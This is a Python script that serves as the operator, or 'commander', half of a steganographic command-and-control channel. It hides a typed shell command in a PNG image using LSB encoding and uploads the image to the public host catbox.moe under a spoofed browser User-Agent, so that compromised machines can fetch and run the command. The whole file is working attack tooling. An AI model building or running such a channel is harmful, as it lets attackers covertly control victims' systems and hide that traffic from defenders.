import os
import sys

import requests
from dotenv import load_dotenv
from stegano import lsb

# TEMPLATE_IMAGE = "mbappe.png"
# PAYLOAD_IMAGE = "mbappe_injected.png"
# CATBOX_API_URL = "https://catbox.moe/user/api.php"

def upload_to_catbox(image_path: str,
                     upload_url: str):

    print("Uploading to Catbox...")
    headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
    try:
        with open(image_path, 'rb') as f:
            data = {'reqtype': 'fileupload'}
            files = {'fileToUpload': f}
            response = requests.post(upload_url, data=data, files=files, headers=headers)
            
            if response.status_code == 200:
                print(f"Upload Success")
                return response.text.strip()
            else:
                print(f"Upload Failed. Status: {response.status_code}")
                return None
    except Exception as e:
        print(f"Network Error: {e}")
        return None

def create_payload(command: str,
                   template_image: str,
                   payload_image: str):
    if not os.path.exists(template_image):
        print(f"Error: '{template_image}' not found. Please add a PNG file with this name.")
        sys.exit(1)

    print(f"Hiding command: '{command}'")
    try:
        secret = lsb.hide(payload_image, command)
        secret.save(template_image)
        print(f"Payload saved as '{template_image}'")
        return True
    except Exception as e:
        print(f"Encoding Error: {e}")
        return False

def main() -> None:
    env_path: str = os.path.join(os.path.dirname(__file__), ".env")
    loaded: bool = load_dotenv(env_path)
    if not loaded:
        print(f"No environment file found at {env_path}")
        sys.exit(1)
    
    payload_image_path: str = input("Enter filepath for payload image: ")
    if not os.path.isfile(payload_image_path):
        print(f"No such file found: {payload_image_path}")
        sys.exit(1)
    
    template_image_path: str = input("Enter filepath for template image: ")
    if not os.path.isfile(template_image_path):
        print(f"No such file found: {template_image_path}")
        sys.exit(1)

    CATBOX_API_URL: str = "https://catbox.moe/user/api.php"

    print("SOCIAL STEGO C2 (COMMANDER)")
    cmd = input("Enter command to execute (e.g., uname -a): ")
    if create_payload(cmd, template_image_path, payload_image_path):
        url = upload_to_catbox(template_image_path, CATBOX_API_URL)
        if url:
            print("\n" + "="*50)
            print(f"Payload injected Image uploaded here:\n{url}")
            print("="*50)


if __name__ == "__main__":
    main()